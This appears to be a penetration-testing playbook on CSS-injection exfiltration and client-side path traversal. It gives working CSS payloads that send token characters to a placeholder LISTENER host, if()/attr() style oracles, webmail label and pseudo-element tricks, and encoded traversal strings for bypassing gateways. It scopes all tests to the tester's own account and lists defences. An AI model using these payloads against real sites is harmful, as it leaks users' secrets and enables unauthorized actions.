# CSS Exfiltration Beyond Attribute Selectors, and CSPT Depth

Extends `xss-html-css.md` (CSS injection, attribute-selector token exfil) and `resource-path.md` (CSPT basics). Prove with **your own test account's** token/value and a listener on an approved, harness-allocated port; never exfiltrate other users' data.

## CSS exfiltration — pick the primitive by what you can inject

| You control | Technique | Notes / limits |
|---|---|---|
| A `<style>` block or a CSS stylesheet URL (`<link>`), values readable from HTML attributes | attribute selectors `input[name=csrf][value^="a"]{background:url(//LISTENER/a)}` | needs the secret in an **attribute** (not `.value` after typing); one request per prefix extension — either iterate with reloads/`@import` chaining or use the recursive-`@import` server trick so the browser fetches the next stylesheet after each hit |
| Secret is in text content, not an attribute | **font ligature/size oracle**: a custom font whose ligatures change glyph width + `@font-face` with `unicode-range`, combined with a scrollbar/`:target`/container-based observable | heavier setup; usable when `style-src` allows your CSS and `font-src` allows your origin; test in a lab first |
| Style *attribute* injection only (`style="…"` in injected markup) | no `<style>` allowed, but CSS conditional functions (`if()`, container style queries) test an attribute of the same element or a custom property the page sets (below) | browser-version-dependent; confirm support in the browser under test before claiming exposure |
| Only `@import` / `<link rel=stylesheet>` to attacker origin allowed | any of the above, loaded cross-origin; CSP `style-src` is the gate | check `style-src`/`default-src`; `img-src`/`font-src` decide whether the exfil request can leave |
| HTML injection but no script, CSS blocked | dangling markup instead → `xss-html-css.md` (Dangling-Markup section) | |

Procedure: (1) show injection reaches CSS context (a visible style change you control); (2) pick the secret location (attribute vs text, `value` property vs attribute) with your own account; (3) run the oracle against your own value; (4) report the recovered number of characters, the CSP directives that allowed it (`style-src`, `img-src`/`font-src`, `connect-src`), and the negative control (CSP `style-src 'self'` with nonce blocks the injected stylesheet).

Defences to compare against: strict `style-src` with nonces, CSS sanitisation stripping `@import`/`url()`/`image-set()`, `Referrer-Policy`, secrets kept out of reflected attributes. Webmail is a surface (own mailbox only).

### An inline style that tests a value

**Assumption:** without `<style>` or `@import`, CSS can restyle but not read. `if(style(…))` picks a URL by the value of a custom property.
**Signal:** your text lands in a `style` attribute, and `<style>` and `<link>` are refused.
**Where:** an element that also carries the value (`data-uid`, `title`).
**Test** (your own value; one CSS property per guess, since one refused address silences the whole declaration): Chromium 159 refuses an address to a property holding an `attr()` value, so the published form, which fetches the branch that matches, is silent there. But `attr(name type(guess))` holds a value only when the attribute is that guess: on a wrong guess nothing is refused and the `else` address is fetched.
```html
<div data-role="user" style='display:list-item;border:9px solid;
 --a:attr(data-role type(admin));background-image:if(style(--a:zz): none; else: url(//LISTENER/not-admin));
 --b:attr(data-role type(user));list-style-image:if(style(--b:zz): none; else: url(//LISTENER/not-user));
 --c:attr(data-role type(guest));border-image-source:if(style(--c:zz): none; else: url(//LISTENER/not-guest))'>x</div>
```
A guess is a word (`admin`, `x42`); `type(<number>)` tells a number from the rest. A custom property the page itself sets is read directly: `background:if(style(--role:"admin"): url(//LISTENER/admin); else: url(//LISTENER/other))`.
**Proof:** `/not-admin` and `/not-guest` arrive and `/not-user` does not; changing `data-role` to `admin` moves the gap.
**Not it:** no request at all (a CSP `img-src`, or a browser without `if()`); every guess arriving, so the value is none of them.
**Siblings:** the published form in other engines, tried in the browser the users have.

### A long token from one stylesheet

**Assumption:** each character costs a reload or a recursive `@import`, so blocking those caps the leak. One sheet tests the start, the end and every short chunk at once, and overlapping chunks chain into the whole value offline.
**Signal:** one `<style>` injection, a long token in `href` or `value`, `@import` blocked.
**Test** (your own token): nest start, end and chunk selectors under one that picks the element. One start and one end match, so each has one property; many chunks match, so each needs its own, since rules sharing a property override each other:
```css
a[href*="token="]{background:var(--s,none),var(--e,none),var(--c00a,none);
  &[href*="token=00"]{--s:url(//LISTENER/s/00)}
  &[href$="ff"]{--e:url(//LISTENER/e/ff)}
  &[href*="00a"]{--c00a:url(//LISTENER/c/00a)}}
```
If a parameter follows the token, match the end as `[href*="ff&next"]`. A hidden input loads no background: put the rule on a visible ancestor with `:has()`. Choose the chunk length by alphabet: 3 characters for hex (4,096 rules), 2 for mixed letters and digits (3,844); add longer chunks while too many candidates remain. A 12-character hex token took 223 KB to 1.3 MB of CSS.
**Proof:** the received chunks rebuild your token, with a handful of candidates at most over repeated runs.
**Not it:** only a prefix; a chunk that also matches elsewhere in the URL, so count candidates instead of taking the first path.
**Siblings:** the same graph over any attribute holding a key or a sign-in link.

### CSS and markup rendered inside the application

**Assumption:** allowed HTML and CSS only change how a message looks. A label clicks a host control, a pseudo-element inherits its element's click handler, a sanitizer that re-serialises CSS turns escapes back into syntax, and image proxies rewrite only the URL forms they recognise.
**Signal:** others' `style`, `<style>` or `<label>` rendered in the app's own DOM.
**Where:** webmail, preview panes, `contenteditable` drafts.
**Test** (your own mailbox; `HOSTID`, `.WIRED` are real controls of the page, harmless and reversible ones; the second line needs selectors that reach the host page, not prefixed by the sanitizer):
- `<label for=HOSTID>read more</label>`
- `.WIRED:before{content:" ";position:fixed;width:100%;height:100%;z-index:9}`, then click unrelated text
- `background:image-set(var(--x,'https://LISTENER/a'))`; `:before{content:url(/\5c/LISTENER/b)}`
- `@keyframes \7b\7d\7d\2a{}`: unescaped braces in the served CSS are the mutation
- `option+option:checked{background:url(//LISTENER/k)}` over an injected `<select>`: reports what is chosen

**Proof:** the host action runs, or the listener gets your canary; without that property or selector it does not.
**Not it:** a plain `<img>` tracking pixel; a message framed on a separate origin; a `for` matching nothing.
**Siblings:** a `<style>` carried into a draft by paste; CSS-hidden text that an AI reader still follows.

## CSPT — depth

Basics, CSPT-to-XSS and CSPT-to-CSRF: `resource-path.md`.

1. **Find sinks in bundles, not just the DOM.** Grep minified bundles and source maps for `fetch(\`…${`, `axios.(get|post)(\`…${`, `new URL(` + concatenation, `XMLHttpRequest.open(` with a path built from `location`, route params, `postMessage` data or `localStorage`. Burp's CSPT-oriented extensions (e.g. the "CSPT" scanner extension) and DOM Invader automate source→sink tracing; verify an extension is installed (`command -v`/Burp BApp) before promising it.
2. **Source variety.** Route param (`/users/:id`), query/fragment, JSON loaded earlier, `postMessage`, cookie/storage, and **server-reflected** values rendered into the page that the client JS then reads. A source an attacker can only set for themselves (a stored profile field fetched on *others'* page views) is the stored variant.
3. **Traversal encodings when a WAF, router or gateway inspects the path.** The client normalizes the path only if the `../` is literal at request time; the *server* may decode afterwards. Test: `../`, `..%2f`, `%2e%2e/`, `%2e%2e%2f`, `..%252f` (double decode), `..;/` (Tomcat/Spring path parameters), `\..\` where backslash is treated as separator, and mixed literal/encoded segments. Compare client-sent URL (devtools) to what the server routed (response difference).
4. **Query/fragment truncation.** `?` or `#` in the injected segment drops the rest of the app's fixed suffix (`${id}/profile` → `…/admin/x?/profile`); a `%23` is decoded by some servers as a fragment.
5. **Gadget endpoints worth reaching** (same-origin only, response is what counts): an endpoint that echoes attacker-supplied content with an HTML/JS `Content-Type` (error pages, preview/export, JSONP); a **redirect** endpoint (open redirect turns CSPT into a cross-origin fetch the app then trusts); an image-proxy/resizer on the same origin (for example Cloudflare Image Resizing `/cdn-cgi/image/…`, framework `_next/image`) that fetches an attacker URL and serves it with a content type the app or a CSP-allowed origin will accept; static asset routes that allow host-controlled files. Prove with a harmless endpoint on your own fixture, not by pivoting to others' data.
6. **CSPT-to-CSRF specifics.** The request keeps the user's cookies and any custom header the app attaches (CSRF token, `Authorization`, `X-Requested-With`), so token-protected state changes become reachable; the method stays the app's own (POST/PUT/DELETE chosen by the vulnerable code), and the body is whatever the app sends. Rank by the **state-changing endpoints reachable with that method and body**, and show the proof on an owned-account harmless endpoint.
7. **Negative control.** Same request with the traversal removed hits the intended endpoint; with a server that rejects `..` segments or a client that applies `encodeURIComponent` to the segment the traversal is neutralised — record which.

## Completion

CSS exfil: injection proof, secret location, oracle used, characters recovered from your own value, CSP directives, control. CSPT: source, sink (file:line in the bundle), traversal encoding that reached the target, endpoint reached, why it matters (XSS/CSRF/read), control.
